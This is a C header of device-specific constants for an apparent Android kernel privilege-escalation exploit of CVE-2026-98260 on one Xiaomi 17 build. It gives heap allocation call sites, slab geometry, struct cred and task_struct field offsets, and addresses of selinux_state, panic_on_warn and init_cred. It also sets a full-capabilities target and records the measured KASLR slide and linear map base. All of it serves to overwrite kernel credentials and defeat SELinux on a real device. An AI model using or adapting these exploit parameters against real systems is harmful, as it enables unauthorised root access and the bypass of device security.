/*
 * pudding_profile.h — CVE-2026-98260 constants for
 *   Xiaomi 17 / pudding / 25113PN0EC
 *   kernel 6.12.69-android16-6-g43b5ab7e247d-abogki561813157-4k
 *   HyperOS OS4.0.6.0.XPCCNXM, page size 4096
 *
 * Every constant below was derived from the device's own boot_b partition
 * (read-only dump, sha256 ce82db19…024f9) with retool/recover.py — kallsyms
 * located structurally, struct layout taken from the embedded BTF.  Nothing
 * here is guessed or borrowed from another device.
 *
 * Verified against live /proc/kallsyms on 2026-12-05:
 *   16/16 symbols consistent, slide = 0x1820e00000, slide & 0x1fffff == 0.
 *
 * Do NOT reuse on any other build.  Even a different -abogki tag means the
 * call sites and struct offsets may move.
 */
#ifndef PUDDING_PROFILE_H
#define PUDDING_PROFILE_H

/* ---------------------------------------------------------------- *
 * do_timer_create -> kmem_cache_alloc_noprof, site = instruction    *
 * after the bl.  low21 is slide-invariant (slide is 2 MiB aligned). *
 * ---------------------------------------------------------------- */
#define STATIC_TIMER_SITE   0xffffffc0801f9338ULL   /* do_timer_create+0xac */
#define TIMER_SITE_LOW21    0x1f9338ULL
/* secondary candidate: do_timer_create+0x58c, the per-clock path */
#define STATIC_TIMER_SITE_ALT      0xffffffc0801f9818ULL
#define TIMER_SITE_ALT_LOW21       0x1f9818ULL

/* do_timer_create entry (for sanity: site - entry should be 0xac) */
#define DO_TIMER_CREATE     0xffffffc0801f928cULL

/* ---------------------------------------------------------------- *
 * prepare_creds -> kmem_cache_alloc_noprof                          *
 * ---------------------------------------------------------------- */
#define STATIC_CRED_SITE    0xffffffc08011b98cULL   /* prepare_creds+0x2c */
#define CRED_SITE_LOW21     0x11b98cULL
#define STATIC_CRED_SITE_ALT 0xffffffc08011bb84ULL  /* prepare_creds+0x224 */

/* ---------------------------------------------------------------- *
 * task_struct allocation lives in dup_task_struct on 6.12          *
 * (copy_process delegates to it — do not scan copy_process).        *
 * ---------------------------------------------------------------- */
#define STATIC_TASK_SITE    0xffffffc0800ddad0ULL   /* dup_task_struct+0x58 */
#define TASK_SITE_LOW21     0xddad0ULL
#define STATIC_TASK_SITE_ALT 0xffffffc0800ddfa0ULL  /* dup_task_struct+0x528 */

/* ---------------------------------------------------------------- *
 * object sizes / slab cache geometry                                *
 * Confirmed against live /proc/slabinfo, not guessed:                *
 *   posix_timers_cache  objsize=256  objperslab=32  pagesperslab=2  *
 *   cred                objsize=192  objperslab=21  pagesperslab=1  *
 *   task_struct         objsize=6208 objperslab=5   pagesperslab=8  *
 * ---------------------------------------------------------------- */
#define TIMER_ALLOC         0x100ULL   /* sizeof(k_itimer), BTF exact      */
#define TIMER_CACHE_ORDER   1          /* 2 pages = 8 KiB, 32 slots        */
#define CRED_ALLOC          0xc0ULL    /* SLUB-rounded sizeof(struct cred) */
#define CRED_REQ            0xb8ULL    /* BTF sizeof(struct cred)          */
#define TASK_ALLOC_BYTES    0x1440ULL  /* BTF sizeof(task_struct) = 5184   */
                                       /* SLUB rounds to 6208 (0x1840)     */
/* kernel slab cache names on this build (differs from 6.1 upstream) */
#define CACHE_CRED          "cred"     /* not "cred_jar"                   */
#define CACHE_TIMERS        "posix_timers_cache"
#define CACHE_TASK          "task_struct"

/* ---------------------------------------------------------------- *
 * struct cred field offsets (BTF, byte offsets)                     *
 * ---------------------------------------------------------------- */
#define CRED_UID_OFF        0x08ULL
#define CRED_GID_OFF        0x0cULL
#define CRED_EUID_OFF       0x18ULL
#define CRED_EGID_OFF       0x1cULL
#define CRED_SUID_OFF       0x10ULL
#define CRED_SGID_OFF       0x14ULL
#define CRED_FSUID_OFF      0x20ULL
#define CRED_FSGID_OFF      0x24ULL
#define CRED_CAP_INH_OFF    0x30ULL   /* cap_inheritable */
#define CRED_CAP_PRM_OFF    0x38ULL   /* cap_permitted   */
#define CRED_CAP_EFF_OFF    0x40ULL   /* cap_effective   */
#define CRED_CAP_BSET_OFF   0x48ULL
#define CRED_CAP_AMB_OFF    0x50ULL
#define CRED_SECURITY_OFF   0x80ULL
#define CRED_USER_OFF       0x88ULL
#define CRED_USER_NS_OFF    0x90ULL
#define CRED_UCOUNTS_OFF    0x98ULL
#define CRED_GROUPS_OFF     0xa0ULL

/* ---------------------------------------------------------------- *
 * struct task_struct (BTF)                                          *
 * ---------------------------------------------------------------- */
#define OFF_TASK_REAL_CRED  0x8f8ULL
#define OFF_TASK_CRED       0x900ULL
#define OFF_TASK_COMM       0x910ULL

/* ---------------------------------------------------------------- *
 * struct k_itimer: timerqueue node offset                           *
 * ---------------------------------------------------------------- */
#define KITIMER_NODE_OFF    0x78ULL   /* BTF: 'it' at 120                 */
#define KITIMER_RCU_OFF     0xf0ULL

/* ---------------------------------------------------------------- *
 * globals (link-time; add slide at runtime)                         *
 * ---------------------------------------------------------------- */
#define SELINUX_STATE_STATIC      0xffffffc0827f9ba0ULL
#define SELINUX_ENFORCING_OFF     0x0ULL
#define SELINUX_INITIALIZED_OFF   0x1ULL
#define SELINUX_POLICYCAP_OFF     0x2ULL
#define PANIC_ON_WARN_STATIC      0xffffffc08254ade0ULL
#define INIT_CRED_STATIC          0xffffffc0825736c0ULL
#define INIT_TASK_STATIC          0xffffffc08255d900ULL
#define ROOT_USER_STATIC          0xffffffc0825721f0ULL
#define INIT_USER_NS_STATIC       0xffffffc082571f78ULL
#define INIT_UCOUNTS_STATIC       0xffffffc082573b88ULL
#define INIT_GROUPS_STATIC        0xffffffc0825736b8ULL

/* target objective for the full-cap path */
#define FULLCAP             0x1ffffffffffULL

/* ---------------------------------------------------------------- *
 * linear map base                                                   *
 * MEASURED on device 2026-12-05 with `timer-pudding base`:          *
 *   KERNEL_BASE = 0xffffff7f56338000  (count=32 of 512 samples)      *
 * This is NOT the 0xffffff7f80000000 that GKI defaults suggest —     *
 * the bootloader/ABL chose a different randomisation.  Do not        *
 * hardcode from documentation; always re-measure per boot.           *
 * ---------------------------------------------------------------- */
#define PAGE_OFFSET_BASE    0xffffff7f56338000ULL  /* measured 2026-12-05 */

/* ---------------------------------------------------------------- *
 * verified runtime values (2026-12-05, boot_id 263e5f34)            *
 * slide = 0x1820e00000, 2 MiB aligned, cross-checked against        *
 * /proc/kallsyms for all 16 derived symbols (16/16 consistent).     *
 * ---------------------------------------------------------------- */

#endif /* PUDDING_PROFILE_H */
